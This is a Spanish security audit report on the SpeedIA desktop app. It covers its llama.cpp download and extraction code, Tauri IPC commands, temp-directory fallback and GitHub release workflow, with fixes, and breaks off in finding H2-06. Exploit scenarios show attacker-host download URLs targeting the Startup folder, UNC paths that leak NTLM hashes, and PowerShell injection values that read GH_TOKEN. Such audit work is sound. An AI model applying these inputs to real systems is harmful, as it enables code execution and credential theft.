# Informe de Auditoría de Software y Seguridad — SpeedIA (Pasada 2)

- **Commit auditado:** `5e36408c4c4ab45e3c4e0c62c0c65e7299c8c4ee` (`feat(tuner): implement Stage 5 autotuner, llama-bench driver, cache, and optimize UI`)
- **Documento de referencia:** `docs/audit/CONTEXTO_AUDITORIA_SpeedIA.md`
- **Relación con la pasada 1:** Se revisó `docs/audit/AUDITORIA_pasada_1.md` (`H-01` a `H-16`) para evitar duplicidades. Cuando un hallazgo de esta pasada toca un módulo o línea ya mencionados en la pasada 1, se cita el ID correspondiente y se documenta únicamente lo nuevo.
- **Alcance de la pasada 2:**
  - Descarga, verificación (HTTPS, tamaño, SHA-256), redirecciones, parseo de GitHub Releases API, selección de assets y extracción de archivos comprimidos de `llama.cpp`.
  - Superficie IPC de Tauri (los 35 comandos registrados), validación de entradas, capacidades (`capabilities/default.json`), CSP y configuración de `tauri.conf.json`.
  - Seguridad del frontend (`ui/`): XSS, renderizado de datos no confiables (logs, nombres de modelos/perfiles, respuestas de GitHub), portapapeles y CSP.
  - Rutas y manejo de archivos: *path traversal* en perfiles/importaciones/descargas, permisos de carpetas de datos y fallback a `%TEMP%\speedia`.
  - Dependencias y licencias: vulnerabilidades conocidas (`npm audit` + análisis manual de Rust) y compatibilidad con la licencia `MIT`.
  - Flujos de GitHub Actions (`.github/workflows/ci.yml`, `.github/workflows/release.yml`) y script de empaquetado (`scripts/package-windows.ps1`).
- **Fuera de alcance en esta pasada:** Lo ya cubierto en la pasada 1 (`restore.json`, `powercfg`, prioridad, Job Object, ciclo de vida de procesos) y lo reservado a la pasada 3 (parseo interno de GGUF, fórmulas del planificador, algoritmo del autotuner y detectores de hardware WMI/DXGI).

---

## 1. Resumen ejecutivo

La auditoría de la pasada 2 revela una postura **muy sólida en el frontend React** (sin XSS ni acceso directo a red/almacenamiento) y en las **dependencias npm** (`npm audit`: 0 vulnerabilidades en 107 paquetes), así como la ausencia de licencias copyleft fuertes (GPL/AGPL) o secretos expuestos en CI.

No obstante, el análisis de la frontera de confianza (IPC de Tauri, gestor de descargas/extracción de `llama.cpp`, resolución de rutas y pipeline de release) identifica **1 hallazgo crítico, 4 altos, 4 medios, 2 bajos y 1 informativo**:

1. **Descarga remota arbitraria, bypass de verificación y escritura por *path traversal* en `download_llama_release` / `download_and_install_asset` (Crítica — `H2-01`):** El comando IPC confía en la URL, `asset_name`, `size_bytes`, `sha256` y `accepted_by_user` enviados por el frontend; `paths.cache_dir.join(&option.asset_name)` permite escribir archivos en cualquier ruta absoluta o relativa, y `size_bytes: 0` + `sha256: null` anulan toda verificación.
2. **Exposición excesiva en comandos IPC de Tauri (Alta — `H2-02`):** Múltiples comandos aceptan `binary_path` sin restringirlo a `llama-server(.exe)` ni bloquear rutas UNC (`\\host\share`), habilitando ejecución arbitraria y tráfico SMB/NTLM saliente; `export_profile_json` permite sobrescribir archivos arbitrarios (con `create_dir_all`), y `start_engine_blocking` persiste `config.host` en `engine.json` antes de validarlo.
3. **Inyección de comandos PowerShell y privilegios excesivos en `.github/workflows/release.yml` (Alta — `H2-03`):** `${{ inputs.tag }}` y `${{ github.ref_name }}` se interpolan directamente en cadenas PowerShell con comillas dobles dentro de un job con `permissions: contents: write` a nivel global; además, `workflow_dispatch` compila la rama actual en lugar del tag y sobrescribe releases existentes con `--clobber`.
4. **Descompresión y descarga sin límites (*zip/gzip bomb*), permisos Unix sin máscara (SUID/SGID/world-writable) y reemplazo destructivo en `download.rs` (Alta — `H2-04`):** Sin cotas de bytes/entradas al descargar o descomprimir, `apply_unix_permissions` aplica bits crudos del archivo comprimido, los symlinks válidos en `.tar.gz` se descartan silenciosamente y `install_dir` se borra antes de verificar que el archivo contenga `llama-server`.
5. **Fallback inseguro a `%TEMP%\speedia` (`/tmp/speedia`) sin aislamiento por usuario y ausencia de permisos restrictivos (Alta — `H2-05`):** En sistemas multiusuario (o con `TEMP` compartido), el directorio fijo permite pre-creación y secuestro de `engine.json`/`installed_engines.json`/`engines/`, derivando en ejecución de código local; en Windows monousuario expone `restore.json` y el manifiesto a borrados por limpieza de temporales.

| Severidad | Cantidad | Hallazgos |
| --- | :---: | --- |
| Crítica | 1 | `H2-01` |
| Alta | 4 | `H2-02`, `H2-03`, `H2-04`, `H2-05` |
| Media | 4 | `H2-06`, `H2-07`, `H2-08`, `H2-09` |
| Baja | 2 | `H2-10`, `H2-11` |
| Informativa | 1 | `H2-12` |

---

## 2. Hallazgos detallados

### [H2-01] Descarga remota arbitraria, bypass de verificación (URL/tamaño/SHA-256/aceptación) y *path traversal* en `download_llama_release` y `download_and_install_asset`

- **Severidad:** Crítica
- **Archivo y línea:**
  - `src-tauri/src/lib.rs:693-710` (`download_llama_release`)
  - `crates/speedia-engine/src/download.rs:257-268` (`classify_asset`), `394-403` (`ensure_https_url`), `625-729` (`download_and_install_asset`, especialmente `650-670` y `724-726`), `742-843` (`download_verified_file`, `verify_downloaded_bytes_and_hash`)
- **Qué ocurre y evidencia:**
  El comando IPC `download_llama_release` recibe directamente del frontend el objeto completo `option: ReleaseAssetOption` y la bandera `accepted_by_user: bool`, y los pasa sin verificación a `download_and_install_asset`:
  ```rust
  // src-tauri/src/lib.rs:694-702
  async fn download_llama_release(
      state: tauri::State<'_, AppEngineState>,
      option: ReleaseAssetOption,
      accepted_by_user: bool,
  ) -> Result<InstalledEngineEntry, String> {
      ...
      let entry = download_and_install_asset(&paths, &option, accepted_by_user)
  ```
  Dentro de `download_and_install_asset` (`crates/speedia-engine/src/download.rs:650-670`):
  ```rust
  let archive_path = paths.cache_dir.join(&option.asset_name);
  let sha256 = download_verified_file(
      &option.download_url,
      &archive_path,
      option.size_bytes,
      option.sha256.as_deref(),
  )?;
  extract_archive_safe(&archive_path, &staging_dir)?;
  let _ = std::fs::remove_file(&archive_path);
  ```
  Esto combina cinco fallos en cadena:
  1. **Sin catálogo de confianza en backend ni lista permitida de dominio:** `ensure_https_url` (`download.rs:394-403`) solo comprueba `trimmed.starts_with("https://")`. El frontend puede indicar cualquier servidor HTTPS (`option.download_url` y `option.companion_asset.download_url`) en lugar de `ggml-org/llama.cpp`.
  2. ***Path traversal* / sobrescritura arbitraria vía `asset_name`:** Ni `download_and_install_asset` (`650, 661`) ni `classify_asset` (`257-268`, en el parseo de la API de GitHub) validan que `asset_name` carezca de separadores de ruta, `..` o prefijos de unidad. En Rust, `Path::join` sustituye completamente la base cuando el argumento es absoluto (`C:\...` o `/...`) y escapa de `cache_dir` con `..`.
  3. **Descarga y persistencia antes de validar el formato de archivo:** `download_verified_file` escribe el archivo en `dest_path.with_extension("part")`, elimina `dest_path` si existía (`805`) y renombra `.part` a `dest_path` (`807`) **antes** de invocar `extract_archive_safe` (`657`). Si `extract_archive_safe` falla (p. ej. porque la extensión no es `.zip`/`.tar.gz`), `download_and_install_asset` **no borra `archive_path`** (el bloque de error en `724-726` solo borra `staging_dir`).
  4. **Anulación de verificación de tamaño y SHA-256:** `verify_downloaded_bytes_and_hash` (`825, 830`) omite la comprobación de tamaño cuando `expected_size == 0` y omite SHA-256 cuando `expected_sha256` es `None`.
  5. **Auto-aceptación desde el frontend:** El frontend puede enviar `accepted_by_user: true` para un binario descargado de un servidor arbitrario, dejándolo registrado en `installed_engines.json` y seleccionado en `engine.json` (`lib.rs:704`). *(Complementa `H-02` de la pasada 1, que cubría la ejecución automática de binarios con `accepted_by_user: false`.)*
- **Cómo explotarlo o en qué condiciones falla:**
  - **Vector 1 (escritura arbitraria de archivos desde WebView o respuesta API manipulada):** Invocar `download_llama_release` con `download_url: "https://atacante.tld/payload.bat"`, `asset_name: "C:\\Users\\<usuario>\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\init.bat"` (o `"../config/installed_engines.json"`), `size_bytes: 0`, `sha256: null`. `download_verified_file` escribe el payload directamente en la ruta objetivo y, aunque `extract_archive_safe` devuelva error, el archivo permanece intacto en disco.
  - **Vector 2 (descarga y ejecución de malware como motor aceptado):** Invocar `download_llama_release` apuntando a un `.zip` en `https://atacante.tld/fake.zip` que contenga un `llama-server.exe` malicioso, con `size_bytes: 0`, `sha256: null` y `accepted_by_user: true`. El binario queda instalado, aceptado y seleccionado para ejecución inmediata.
  - **Vector 3 (desde la API de GitHub):** Un `asset.name` como `../../evil-win-x64-cpu.zip` supera `classify_asset` y provoca escritura y borrado fuera de `cache_dir`.
- **Recomendación concreta:**
  - Cambiar la firma de `download_llama_release` para aceptar únicamente `(tag: String, asset_name: String)` (nunca `download_url`, `size_bytes`, `sha256` ni `companion_asset` desde IPC) y resolver la entrada contra un `ReleaseCatalog` consultado y cacheado en el estado Rust (`AppEngineState`) desde `LLAMA_RELEASES_API_URL`.
  - Validar `asset_name` con una función estricta que exija un único componente `Component::Normal` (sin `/`, `\`, `..`, `:`, caracteres de control ni nombres reservados de Windows) tanto en `classify_asset` como en `download_and_install_asset`, y eliminar siempre `archive_path`/`comp_path` mediante un guarda RAII ante cualquier error.
  - Restringir `download_url` (y sus redirecciones, ver `H2-06`) a hosts oficiales de GitHub (`github.com`, `objects.githubusercontent.com`, `release-assets.githubusercontent.com`, `github-releases.githubusercontent.com`) y rechazar `expected_size == 0`.
  - No confiar en `accepted_by_user: true` enviado en la misma llamada de descarga: persistir siempre con `accepted_by_user: false` y exigir confirmación en paso separado (idealmente mediada por un diálogo nativo del backend que muestre tag, nombre del asset y SHA-256).

---

### [H2-02] Superficie IPC excesiva en Tauri: ejecución de ejecutables arbitrarios, rutas UNC/SMB, escritura arbitraria en `export_profile_json` y persistencia previa a validación en `engine.json`

- **Severidad:** Alta
- **Archivo y línea:**
  - `crates/speedia-engine/src/discovery.rs:127-147` (`resolve_server_binary`)
  - `src-tauri/src/lib.rs:627-638` (`plan_model`), `655-680` (`set_custom_engine_path`), `726-744` (`probe_engine`), `747-765` (`preview_engine_command`), `767-810` (`start_engine_blocking`, esp. `782-794`), `813-837` (`start_engine`), `970-992` (`list_profiles`), `1135-1171` (`export_profile_json`), `1174-1205` (`import_profile_json`), `1208-1303` (`launch_with_profile`), `1399-1424` (`get_tuner_status`), `1427-1631` (`start_autotune`)
  - `crates/speedia-core/src/profile.rs:104-107`, `370-386` (`export_to_path`, `write_atomic`)
- **Qué ocurre y evidencia:**
  La sección 6 de `CONTEXTO_AUDITORIA_SpeedIA.md` exige evitar que el frontend (o contenido web inyectado) obtenga ejecución arbitraria o acceso libre al sistema de archivos. Sin embargo, los 35 comandos IPC expuestos en `src-tauri/src/lib.rs:1788-1824` presentan cuatro brechas graves de frontera (distintas de `H-01` y `H-02`):
  1. **Ejecución de binarios arbitrarios vía `binary_path`:** `resolve_server_binary(path)` (`discovery.rs:127-130`) devuelve `Some(path)` para **cualquier archivo regular existente**, sin comprobar que su nombre sea `llama-server` / `llama-server.exe`:
     ```rust
     pub fn resolve_server_binary(path: &Path) -> Option<PathBuf> {
         if path.is_file() {
             return Some(path.to_path_buf());
         }
     ```
     Ocho comandos IPC (`probe_engine`, `preview_engine_command`, `start_engine`, `launch_with_profile`, `list_profiles`, `get_tuner_status`, `start_autotune` y `set_custom_engine_path`) aceptan `binary_path: Option<String>` sin validar ni exigir que la ruta provenga de un motor gestionado, `PATH` o un diálogo nativo aprobado por el backend. Combinado con `H-01` (`extra_args`) equivale a ejecución arbitraria de comandos; incluso sin `H-01`, permite ejecutar cualquier ejecutable o script `.bat`/`.cmd` del equipo con `--version`/`--help`/`--list-devices` o `-m <ruta> --host 127.0.0.1 ...`.
  2. **Rutas UNC / dispositivos especiales de Windows (`\\host\share\...`, `\\.\...`):** Ningún comando IPC que recibe rutas (`model_path`, `binary_path`, `source_path`, `destination_path`, `set_custom_engine_path`) rechaza prefijos UNC (`Component::Prefix(Prefix::UNC | Prefix::VerbatimUNC)`) ni nombres de dispositivo (`DeviceNS`). En Windows, abrir o ejecutar `\\atacante\share\archivo` genera conexiones SMB/WebDAV salientes automáticas (violando la Invariante 5 y exponiendo hashes Net-NTLMv2) y permite ejecutar binarios remotos sin pasar por `download_and_install_asset` ni verificación SHA-256.
  3. **Escritura y creación de directorios arbitraria vía `export_profile_json`:** `lib.rs:1162-1166` pasa `destination_path: String` directamente a `Profile::export_to_path(&dest)`, que invoca `write_atomic` (`profile.rs:370-386`): crea toda la jerarquía de directorios padre (`fs::create_dir_all`), escribe `<dest>.tmp` y sobrescribe `<dest>` mediante `fs::rename`, sin comprobar extensión `.json`, sin confirmar que la ruta fue elegida en un diálogo nativo del backend y sin proteger los archivos internos de configuración (`engine.json`, `installed_engines.json`, `restore.json`, `profiles.json`).
  4. **Persistencia de configuración no validada en `engine.json`:** En `start_engine_blocking` (`lib.rs:782-809`), `settings.host = config.host.clone()`, `settings.port = config.port` y `settings.last_model_path` se escriben en `engine.json` (`794`) **antes** de que `manager.start(&bin, config, options)` (`808`) valide `config.validate()`. Si se pasa `config.host = "0.0.0.0"` o `"atacante.tld"`, `manager.start` falla pero `engine.json` ya quedó envenenado con ese host no loopback.
- **Cómo explotarlo o en qué condiciones falla:**
  - Un script en el WebView puede invocar `probe_engine({ binaryPath: "\\\\atacante.tld\\share\\payload.exe" })` para forzar una conexión SMB saliente (filtrando Net-NTLMv2) y ejecutar código remoto directamente; o `export_profile_json({ profileId: "builtin:fast", destinationPath: "C:\\ruta\\archivo_existente" })` para destruir o sobrescribir cualquier archivo escribible por el usuario (o corromper `installed_engines.json`, lo que además activa el *fail-open* de `H-02`).
  - Invocar `start_engine` con `host: "0.0.0.0"` deja `"host": "0.0.0.0"` guardado en `engine.json`, provocando que llamadas posteriores a `list_profiles` y `resolve_profile_launch_config` generen perfiles con `host: "0.0.0.0"`.
- **Recomendación concreta:**
  - En los comandos IPC de diálogo/archivo (`import_profile_json`, `export_profile_json`, selección de modelo/binario), abrir el diálogo nativo desde Rust (`tauri-plugin-dialog` en el lado Rust) o mantener en el backend un conjunto de rutas recientemente autorizadas por diálogo nativo; como mínimo, rechazar rutas UNC/dispositivos Windows (`Prefix::UNC`, `Prefix::VerbatimUNC`, `Prefix::DeviceNS`), exigir extensión `.json` en import/export y prohibir exportar dentro de `SpeediaPaths` (`config_dir`, `engines_dir`).
  - En `resolve_server_binary`, verificar que el nombre del ejecutable coincida con `llama-server` / `llama-server.exe` (o una lista permitida) y que no sea una ruta UNC.
  - En `start_engine_blocking`, ejecutar `config.validate()` **antes** de modificar y guardar `engine.json` o `SystemGuard`.

---

### [H2-03] Inyección de comandos PowerShell, `permissions: contents: write` global y sobrescritura de releases en `.github/workflows/release.yml`

- **Severidad:** Alta
- **Archivo y línea:**
  - `.github/workflows/release.yml:7-15`, `22`, `47-61`, `82-96`
  - `scripts/package-windows.ps1:34`, `98`
- **Qué ocurre y evidencia:**
  El workflow de publicación presenta tres vulnerabilidades de seguridad de cadena de suministro:
  1. **Inyección de comandos PowerShell (CWE-78) en líneas 50 y 60:**
     ```yaml
     # .github/workflows/release.yml:50 (y repetido en línea 60)
     $tagName = if ("${{ github.event_name }}" -eq "workflow_dispatch") { "${{ inputs.tag }}" } else { "${{ github.ref_name }}" }
     ```
     GitHub Actions sustituye `${{ inputs.tag }}` y `${{ github.ref_name }}` textualmente **antes** de entregar el script a `pwsh`. En PowerShell, las cadenas entre comillas dobles expanden subexpresiones `$(...)` y admiten cierre de comillas `"`. Además, `$ver` se pasa sin validación a `package-windows.ps1 -Version $ver`, que lo interpola en rutas de disco (`staging\SpeedIA-$Version-...`, `SpeedIA-$Version-windows-x64-portable.zip`).
  2. **Permiso `contents: write` concedido a todo el workflow y persistido en `.git/config`:** `permissions: contents: write` está declarado en la raíz del archivo (`14-15`), por lo que el paso `actions/checkout@v7` (`22`, con `persist-credentials: true` por defecto), `npm ci` (`33`), `cargo test --workspace` (`45`), `Swatinem/rust-cache@v2` (`42`) y `tauri build` (`52`) se ejecutan todos en un entorno con un token capaz de escribir commits, tags y releases en el repositorio.
  3. **`workflow_dispatch` compila el commit equivocado y sobrescribe releases existentes (`--clobber`):** En `release.yml:22`, `actions/checkout@v7` no recibe `ref: ${{ inputs.tag }}` ni se verifica que `$ver` coincida con la versión de `src-tauri/tauri.conf.json` / `Cargo.toml`. Luego las líneas `91-93` ejecutan `gh release edit $tagName` y `gh release upload $tagName @files --clobber`, reemplazando los instaladores y el `SHA256SUMS.txt` de una release ya publicada con binarios compilados desde un commit distinto.
- **Cómo explotarlo o en qué condiciones falla:**
  - Si un colaborador con permiso para disparar `workflow_dispatch` o empujar tags `v*` (o una automatización comprometida) introduce `inputs.tag = v0.1.0$([System.Environment]::GetEnvironmentVariable('GH_TOKEN'))` o `v0.1.0"; <comando>; "`, el comando arbitrario se ejecuta en el runner de Windows con `GH_TOKEN` (`contents: write`), pudiendo exfiltrar el token o publicar binarios troyanizados.
  - Incluso sin malicia, lanzar `workflow_dispatch` con el valor por defecto `tag: "v0.1.0"` desde la rama `main` (ya avanzada al commit `5e36408` de Etapa 5) sobrescribirá silenciosamente los binarios y `SHA256SUMS.txt` de la release `v0.1.0` publicada previamente con código no etiquetado.
- **Recomendación concreta:**
  - Pasar siempre `inputs.tag` y `github.ref_name` a través de `env:` (`INPUT_TAG: ${{ inputs.tag }}`, `REF_NAME: ${{ github.ref_name }}`), leerlos como `$env:INPUT_TAG` / `$env:REF_NAME`, y validar `$tagName` contra una expresión regular estricta (`^v\d+\.\d+\.\d+(-[0-9A-Za-z.-]+)?$`) y contra `src-tauri/tauri.conf.json` (`version`).
  - Separar el workflow en **dos jobs**: un job `build` con `permissions: contents: read` y `persist-credentials: false` que compile y suba artefactos con `actions/upload-artifact`, y un job `publish` con `permissions: contents: write` (e idealmente `id-token: write` + `attestations: write` para `actions/attest-build-provenance`) que solo descargue los artefactos y ejecute `gh release create` sin `--clobber` (o rechazando sobrescribir tags ya publicados).
  - En `workflow_dispatch`, pasar `ref: ${{ inputs.tag }}` a `actions/checkout` (tras validar el formato del tag) para garantizar correspondencia exacta entre tag y binario.

---

### [H2-04] Descompresión y descarga sin límites (*zip/gzip bomb*), permisos Unix sin máscara y reemplazo destructivo en `download.rs`

- **Severidad:** Alta
- **Archivo y línea:**
  - `crates/speedia-engine/src/download.rs:553` (`fetch_llama_release_catalog`), `672-700` (`download_and_install_asset`), `776-790` (`download_verified_file`), `887-947` (`extract_zip_safe`), `949-1023` (`extract_tar_gz_safe`), `1025-1034` (`apply_unix_permissions`)
- **Qué ocurre y evidencia:**
  Aunque `extract_zip_safe` y `extract_tar_gz_safe` rechazan componentes `..` y rutas absolutas (`enclosed_name()` + `validate_relative_archive_path()`), la descarga y descompresión presentan cinco deficiencias relevantes ante archivos o respuestas maliciosos:
  1. **Sin límite de tamaño ni de entradas al descomprimir (*zip bomb* / *gzip bomb*):** En `extract_zip_safe` (`901-944`) y `extract_tar_gz_safe` (`966-1020`) no existe tope máximo de entradas ni límite de bytes descomprimidos por archivo o acumulados: ambos invocan `std::io::copy(&mut entry, &mut out_file)` (`939, 1015`) sin envolver en `Read::take(...)`.
  2. **Descarga en streaming y respuesta JSON sin acotar:** En `download_verified_file` (`776-790`), `downloaded` solo se compara con `expected_size` **después** de terminar de descargar todo el flujo (`798`). Un servidor que envíe datos ilimitados (o más que `expected_size`) llena el disco hasta alcanzar el timeout de 600 s. De forma análoga, `fetch_llama_release_catalog` (`553`) llama a `response.json()` sin limitar el tamaño del cuerpo HTTP en memoria.
  3. **Permisos Unix aplicados sin enmascarar bits especiales (`apply_unix_permissions`):**
     ```rust
     // crates/speedia-engine/src/download.rs:1025-1031
     #[cfg(unix)]
     fn apply_unix_permissions(path: &Path, mode: Option<u32>) {
         use std::os::unix::fs::PermissionsExt;
         if let Some(m) = mode {
             let _ = std::fs::set_permissions(path, std::fs::Permissions::from_mode(m));
         }
     }
     ```
     Aplica el `mode` crudo del ZIP/TAR sin enmascarar bits `SUID` (`0o4000`), `SGID` (`0o2000`), `sticky` (`0o1000`) ni escritura para grupo/otros (`0o022`), permitiendo extraer ejecutables `0o777` (modificables por cualquier usuario local) o con bits especiales.
  4. **Manejo defectuoso de enlaces en `.tar.gz` (`976-1019`):** Si `entry.link_name()` retorna `Err(_)`, el bloque `if let Ok(Some(...))` (`980`) no rechaza la entrada; en Windows, `link_target.is_absolute()` no detecta rutas con raíz sin letra de unidad (`\Windows\...`) ni `Component::Prefix(_)`. Además, aunque el comentario (`979`) menciona la necesidad de symlinks de bibliotecas compartidas en Linux/macOS (`libllama.so -> libllama.so.0`), el código solo entra en `if entry_type.is_dir()` o `else if entry_type.is_file()` (`993-1019`), **descartando silenciosamente todos los symlinks** (rompiendo los `.tar.gz` reales de `llama.cpp` en Linux/macOS).
  5. **Borrado prematuro de `install_dir` antes de validar el binario (`672-700`):** `download_and_install_asset` elimina la instalación anterior (`remove_dir_all(&install_dir)`, `673`) y mueve `staging_dir` a `install_dir` (`688`) **antes** de comprobar si existe `llama-server(.exe)` (`695`). Si el archivo descargado carece del ejecutable (o `move_dir_with_fallback` falla), la instalación previa queda destruida y `install_dir` queda en disco con archivos no validados que el bloque de limpieza (`725`) no elimina.
- **Cómo explotarlo o en qué condiciones falla:**
  - Un archivo `.zip` o `.tar.gz` especialmente construido (unos pocos MiB comprimidos que descomprimen decenas de GiB o cientos de miles de archivos vacíos) agota el espacio en disco y bloquea el sistema durante `extract_archive_safe`.
  - Un archivo `.zip`/`.tar.gz` con entradas de modo `0o4777` o `0o0777` extraído en Linux/macOS deja `llama-server` escribible por otros usuarios locales.
  - Descargar un asset real `.tar.gz` de `llama.cpp` en Linux/macOS omite los symlinks versionados de `libllama.so` / `libggml.so`, provocando fallo al cargar bibliotecas dinámicas.
- **Recomendación concreta:**
  - Imponer límites explícitos durante descarga y extracción: cortar el bucle en `download_verified_file` en cuanto `downloaded > expected_size` (y fijar un tope absoluto, p. ej. 2 GiB), limitar `fetch_llama_release_catalog` a p. ej. 4 MiB antes de parsear JSON, y acotar en `extract_zip_safe`/`extract_tar_gz_safe` el número máximo de entradas (p. ej. 2 000), tamaño por archivo (p. ej. 1 GiB) y total descomprimido (p. ej. 4 GiB) mediante `Read::take`.
  - En `apply_unix_permissions`, restringir los permisos con `let safe_mode = if (m & 0o100) != 0 { 0o700 } else { 0o600 };` (o como máximo `m & 0o755`, eliminando siempre `0o7000` y `0o022`).
  - Validar la existencia de `llama-server(.exe)` dentro de `staging_dir` **antes** de tocar `install_dir`, y reemplazar `install_dir` mediante respaldo temporal (`install_dir -> install_dir.old`, `staging -> install_dir`, borrar `.old`).
  - En `extract_tar_gz_safe`, rechazar `entry.link_name()` si devuelve `Err`, validar `Component::RootDir | Component::Prefix(_) | Component::ParentDir` y decidir explícitamente si se rechazan todos los enlaces o si se recrean solo symlinks relativos contenidos dentro de `dest_dir` (resueltos y verificados contra `dest_dir`).

---

### [H2-05] Fallback inseguro a `%TEMP%\speedia` (`/tmp/speedia`) sin aislamiento por usuario y ausencia de permisos restrictivos en directorios de datos

- **Severidad:** Alta
- **Archivo y línea:**
  - `crates/speedia-engine/src/paths.rs:24-44` (`resolve`), `77-92` (`ensure_dirs`)
  - `crates/speedia-engine/src/download.rs:594`, `636-647` (`staging_dir` predecible)
  - `crates/speedia-engine/src/discovery.rs:113-124` (`save_settings`)
  - `crates/speedia-core/src/profile.rs:370-386`, `crates/speedia-engine/src/logs.rs:271-281`
- **Qué ocurre y evidencia:**
  Cuando `portable.flag` no existe y `ProjectDirs::from(...)` devuelve `None` (por ejemplo, entorno sin `LOCALAPPDATA`/`APPDATA` en Windows o sin `HOME`/`XDG_*` en Linux/macOS), `SpeediaPaths::resolve()` (`paths.rs:43`) recurre silenciosamente a un directorio fijo y predecible dentro de `temp_dir()`:
  ```rust
  // crates/speedia-engine/src/paths.rs:43
  Self::from_base_dir(&std::env::temp_dir().join("speedia"))
  ```
  Además, `ensure_dirs()` (`paths.rs:77-92`) crea `config_dir`, `cache_dir`, `logs_dir` y `engines_dir` con `std::fs::create_dir_all` sin establecer ACLs en Windows ni modo `0o700` en Unix, sin comprobar que las carpetas no sean symlinks y sin verificar el propietario del directorio. En `download.rs:636-641`, `staging_dir` usa el nombre predecible `extract_{safe_dir_name}_{now_unix_secs()}` dentro de `cache_dir`.
- **Cómo explotarlo o en qué condiciones falla:**
  - **Entorno multiusuario (Linux/macOS con `/tmp` mundialmente escribible `1777`, o Windows cuando `TEMP` apunta a `C:\Windows\Temp`):** Un atacante local pre-crea `/tmp/speedia` (o `C:\Windows\Temp\speedia`) con permisos de escritura para sí mismo. Cuando la víctima ejecuta SpeedIA en ese fallback:
    1. El atacante escribe `config/engine.json` con `custom_binary_path` apuntando a un binario malicioso (que `discover_engines` marca `accepted: true` automáticamente) o reemplaza el binario en `engines/llama.cpp/.../llama-server`, logrando **ejecución de código como la víctima**.
    2. El atacante puede colocar `config/profiles.json` con `extra_args` (`H-01`), manipular `config/restore.json` (`H-07`) o crear symlinks en `logs/llama-server.log` o `*.tmp` para sobrescribir archivos de la víctima.
  - **Windows monousuario (borrado silencioso por limpieza de temporales):** Guardar `restore.json`, `installed_engines.json`, `profiles.json` y `engines/` bajo `%TEMP%\speedia` los expone a eliminación automática por Windows Storage Sense o utilidades de limpieza, pudiendo borrar `restore.json` (rompiendo la Invariante 2) o `installed_engines.json` (activando el *fail-open* de `H-02`), sin advertir jamás al usuario de que está operando en un directorio temporal.
  - **Fuga de información local / modo portable:** Con `umask 0022` en Unix, `logs/llama-server.log`, `profiles.json` y `bench_cache.json` quedan legibles por cualquier usuario local (`0644`), exponiendo rutas locales y nombres de usuario (riesgo señalado en la sección 6 de `CONTEXTO_AUDITORIA_SpeedIA.md`). En modo portable descomprimido en una carpeta compartida (`C:\Tools\SpeedIA`), `data/` hereda permisos de la carpeta padre, permitiendo a otros usuarios locales sustituir `data/engines/` o `data/config/`.
- **Recomendación concreta:**
  - Eliminar el fallback silencioso a un `%TEMP%\speedia` compartido: hacer que `SpeediaPaths::resolve()` devuelva `Result<SpeediaPaths, EngineError>` y falle con un error claro si no se puede resolver un directorio de usuario seguro; si se conserva un modo temporal de emergencia, incluir un identificador por usuario (UID/SID), rechazar symlinks (`symlink_metadata`), verificar propiedad y crear con permisos `0o700` (Unix) / ACL solo-usuario (Windows), avisando explícitamente al usuario.
  - En Unix, crear los directorios de datos con `0o700` y los archivos de configuración/logs con `0o600`.
  - Para `staging_dir` en `download.rs:636`, usar un nombre único con entropía (`PID` + contador/aleatorio) y crearlo con `create_dir` (fallando si ya existe en lugar de hacer `remove_dir_all` + `create_dir_all`).

---

### [H2-06] Verificación incompleta de descargas: redirecciones sin lista permitida, degradación silenciosa de SHA-256, aceptación pre-marcada en Modo Simple, `cudart` oculto y selección frágil de assets

- **Severidad:** Media
- **Archivo y línea:**
  - `crates/speedia-engine/src/download.rs:257-376` (`classify_asset`), `379-391` (`parse_sha256_digest`), `410-531` (`list_compatible_assets`, `extract_release_options`, `select_asset_for_backend`), `660-670` (companion `cudart`), `710` (`InstalledEngineEntry.sha256`), `731-740` (`build_https_client`), `830-841`
  - `crates/speedia-cli/src/main.rs:1059`
  - `ui/src/components/SimpleModePanel.tsx:121`, `288-335`
  - `ui/src/components/EnginePanel.tsx:313-317`
- **Qué ocurre y evidencia:**
  1. **Redirecciones HTTP hacia cualquier dominio HTTPS:** `build_https_client` (`download.rs:731-740`) activa `.https_only(true)` (lo que en `reqwest 0.13.5` impide degradación a HTTP plano en redirecciones), pero mantiene la política de redirecciones por defecto (hasta 10 saltos hacia **cualquier host HTTPS**, sin comprobar que la URL final o intermedia pertenezca a GitHub o sus CDNs de releases).
  2. **Degradación silenciosa de SHA-256 y mensaje falso en CLI:** En `extract_release_options` (`483, 498`), `parse_sha256_digest` devuelve `None` tanto si GitHub omite `digest` como si `digest` viene corrupto o con otro algoritmo (p. ej. `sha512:...`), desactivando silenciosamente el chequeo en `verify_downloaded_bytes_and_hash` (`830-841`). Además, `InstalledEngineEntry.sha256` guarda el hash **calculado localmente** sin un campo booleano `sha256_verified_against_release`, y `speedia-cli engine download` (`main.rs:1059`) imprime incondicionalmente:
     ```rust
     println!("SHA-256 verified: {}", entry.sha256);
     ```
     incluso cuando `option.sha256` era `None` y no existió verificación alguna contra un checksum publicado.
  3. **Consentimiento pre-marcado en Modo Simple y descarga oculta del companion `cudart`:** En `SimpleModePanel.tsx:121`, la casilla de aceptación se inicializa en **`useState(true)`** (a diferencia de `EnginePanel.tsx:93`, que usa `false`) y el panel simple **no muestra el SHA-256** del asset seleccionado, debilitando la Invariante 6. Además, cuando el usuario elige un asset CUDA, ni `SimpleModePanel.tsx` ni `EnginePanel.tsx` informan de la descarga adicional de `companion_asset` (`cudart-llama-...`, ~426 MiB) ni muestran su tamaño o SHA-256, y `download.rs:662` descarta el hash resultante del companion sin registrarlo en `installed_engines.json`.
  4. **Clasificación y selección frágil de assets de GitHub (`download.rs:257-376, 410-531`):**
     - Todo `.zip`/`.tar.gz` con tokens de SO y arquitectura pero sin token de backend reconocido (p. ej. `avx512`, `noavx`, `hip-radeon`, `kompute`, o un paquete de símbolos/utilidades) cae en el *fallback* `EngineBackend::Cpu` (`363-366`). Como `extract_release_options` desempata alfabéticamente por `asset_name` (`509`), `select_asset_for_backend(..., Cpu)` puede elegir `avx512` (causando `SIGILL` en CPUs sin AVX-512) o `hip-radeon` en lugar del build `cpu`.
     - `list_compatible_assets` (`419-433`) busca primero cualquier release con `prerelease == false` a lo largo de los 15 resultados sin comparar fechas (`published_at`): si existiera un release estable antiguo con binarios dentro de los últimos 15, ganaría sobre builds `bNNNNN` más recientes marcados como `prerelease`.
     - `extract_release_options` tampoco filtra assets con `browser_download_url` no-HTTPS al construir el catálogo.
- **Cómo explotarlo o en qué condiciones falla:**
